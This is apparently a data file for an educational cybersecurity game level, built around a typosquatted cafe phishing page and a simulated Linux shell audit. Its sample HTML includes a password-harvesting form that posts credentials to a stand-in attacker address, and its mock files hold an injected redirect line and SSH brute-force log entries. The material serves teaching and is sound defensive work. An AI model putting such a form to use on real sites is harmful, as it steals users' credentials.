// Dept 2: Campus Cafe & Linux Lab (Shell Seal)
// Phishing URL inspection, HTML Page Source clue, interactive Mini Linux CLI, & Field Guide Card #2

export const DEPT2_DATA = {
  id: 'dept2_cafe_linux',
  sealId: 'shell_seal',
  sealName: 'Shell Seal',
  kiosk: {
    title: 'AcademyBrowser // Cafe Self-Order Kiosk',
    url: 'http://cyber-acaderny.local/free-coffee',
    officialUrl: 'https://cafe.cyber-academy.local',
    briefing:
      'Kai almost typed his Academy password into this free-coffee portal! Inspect the URL bar and View Source (index.html) to confirm the phishing trap and find the hidden Linux path.',
    sourceLines: [
      '<!DOCTYPE html>',
      '<html lang="en">',
      '<head>',
      '  <meta charset="UTF-8" />',
      '  <title>FREE ICED LATTE - Cyber Acaderny Portal</title>',
      '</head>',
      '<body>',
      '  <h1>URGENT: Claim Your Free Iced Coffee!</h1>',
      '  <p>Only 5 cups left! Sign in with your Academy password now!</p>',
      '  <form action="http://192.168.55.99/steal-creds" method="POST">',
      '    <input name="cadet_user" placeholder="Academy Username" />',
      '    <input name="cadet_pass" type="password" placeholder="Academy Password" />',
      '    <button type="submit">CLAIM FREE LATTE</button>',
      '  </form>',
      '  <!-- PHANTOM PACKET NOTE: staging config & clue at /opt/cafe-kiosk/.secret_menu -->',
      '</body>',
      '</html>'
    ],
    questions: [
      {
        id: 'q_phish_flag',
        prompt: '1. Which red flags prove this free-coffee page is a phishing trap?',
        options: [
          {
            value: 'typo_http_urgency',
            label: 'Lookalike domain "cyber-acaderny.local" (rn vs m), HTTP, and urgent password prompt'
          },
          {
            value: 'coffee_flavor',
            label: 'The cafe menu only offers iced lattes instead of espresso'
          },
          {
            value: 'safe_portal',
            label: 'Nothing is wrong - local portals always collect Academy passwords'
          }
        ],
        answer: 'typo_http_urgency',
        hint: 'Look closely at "acaderny" (r + n looks like m), plain HTTP, and the POST action to /steal-creds!'
      },
      {
        id: 'q_hidden_path',
        prompt: '2. Which hidden Linux file path is leaked inside the HTML Page Source comment?',
        options: [
          { value: '/var/log/coffee.log', label: '/var/log/coffee.log' },
          { value: '/opt/cafe-kiosk/.secret_menu', label: '/opt/cafe-kiosk/.secret_menu' },
          { value: '/home/kai/passwords.txt', label: '/home/kai/passwords.txt' }
        ],
        answer: ' /opt/cafe-kiosk/.secret_menu'.trim(),
        hint: 'Open the VIEW SOURCE tab and read the green HTML comment near the bottom of index.html.'
      }
    ]
  },
  cli: {
    title: 'TuxOS v6.8 // Linux Lab Shell (/opt/cafe-kiosk)',
    cwd: '/opt/cafe-kiosk',
    prompt: 'cadet@cafe-lab:/opt/cafe-kiosk$',
    briefing:
      'Audit /opt/cafe-kiosk using real Linux commands (type below or tap quick-command chips). Reveal dotfiles, read .secret_menu, grep kiosk.conf for the hijack, grep auth.log for SSH brute-force bursts, and lock down 777 permissions!',
    quickChips: [
      'ls -la',
      'cat .secret_menu',
      'grep redirect kiosk.conf',
      'grep Failed auth.log',
      'chmod 644 kiosk.conf',
      'help'
    ],
    files: {
      '.secret_menu': [
        '# --- PHANTOM PACKET PRANK LOG ---',
        '# Nice catch spotting our typosquatted cafe URL in View Source!',
        '# Why could ANY student hijack the Cafe Kiosk homepage?',
        '# Check kiosk.conf with grep for "redirect" and fix its sloppy 777 permissions!',
        '# Hint: Run chmod 644 kiosk.conf (or chmod 600 kiosk.conf) to lock it down.'
      ],
      'auth.log': [
        'Dec 22 08:05:10 cafe-kiosk sshd[1041]: Accepted publickey for kiosk_admin from 10.10.2.15 port 22 ssh2',
        'Dec 22 08:13:01 cafe-kiosk sshd[1088]: Failed password for invalid user admin from 192.168.55.99 port 22 ssh2',
        'Dec 22 08:13:02 cafe-kiosk sshd[1088]: Failed password for invalid user admin from 192.168.55.99 port 22 ssh2',
        'Dec 22 08:13:03 cafe-kiosk sshd[1089]: Failed password for invalid user root from 192.168.55.99 port 22 ssh2',
        'Dec 22 08:13:04 cafe-kiosk sshd[1089]: Failed password for invalid user kiosk from 192.168.55.99 port 22 ssh2'
      ],
      'kiosk.conf': [
        '# Campus Cafe Kiosk Web Configuration',
        'kiosk_mode=enabled',
        'portal_url=https://cafe.cyber-academy.local',
        'redirect_override=http://cyber-acaderny.local/free-coffee  # INJECTED via 777!',
        'session_timeout=300'
      ],
      'kiosk.conf.secured': [
        '# Campus Cafe Kiosk Web Configuration (SECURED)',
        'kiosk_mode=enabled',
        'portal_url=https://cafe.cyber-academy.local',
        '# redirect_override removed & permissions hardened!',
        'session_timeout=300'
      ],
      'menu.txt': [
        'CYBER CAFE DAILY MENU:',
        '- Espresso Byte .......... 2 Credits',
        '- Matcha Packet Latte .... 3 Credits',
        '- Cold Brew Firewall ..... 3 Credits',
        '(Official Portal: https://cafe.cyber-academy.local)'
      ],
      'order_sync.sh': [
        '#!/bin/bash',
        '# Syncs cafe kiosk orders to kitchen display',
        'source /opt/cafe-kiosk/kiosk.conf',
        'echo "Kiosk online: $portal_url"'
      ]
    }
  },
  guideCard: {
    id: 'guide_phishing_linux',
    title: 'Dept 2: URLs, Phishing, Linux Tree & chmod',
    bullets: [
      'URL Anatomy & HTTP: Scheme + Subdomain + Root Domain (where typosquats hide) + Path + Query. GET reads, POST sends data; codes: 200 OK, 302 Redirect, 403 Forbidden, 404 Not Found, 429 Too Many Hits. An HTTPS padlock means encrypted transit, NOT a trustworthy site!',
      'Phishing, Session Theft & Hygiene: Watch for lookalike domains, fake urgency, and info stealers targeting active browser session cookies. If a password leaks, rotate it immediately and enable MFA + rate limits.',
      'Linux Directory Tree: / (root), /home (user files), /etc (system configs), /var/log (logs), /opt (apps), and hidden .dotfiles.',
      'Linux ls -la, cat & grep: List hidden files/bits with ls -la, read with cat, and run grep Failed auth.log to catch SSH brute-force bursts (like Dept 1 Event 4625).',
      'chmod = Act 1 Least Privilege: Owner/Group/Others map directly to Guest Pass vs. Master Key. Lock 777 configs down to 644 (rw-r--r--) or 600 (rw-------).'
    ]
  },
  journalEntry:
    'Cleared Campus Cafe & Linux Lab! Stopped Kai from falling for cyber-acaderny.local, inspected HTML source, audited /opt/cafe-kiosk with ls -la/cat/grep/chmod, and earned the Shell Seal.'
};
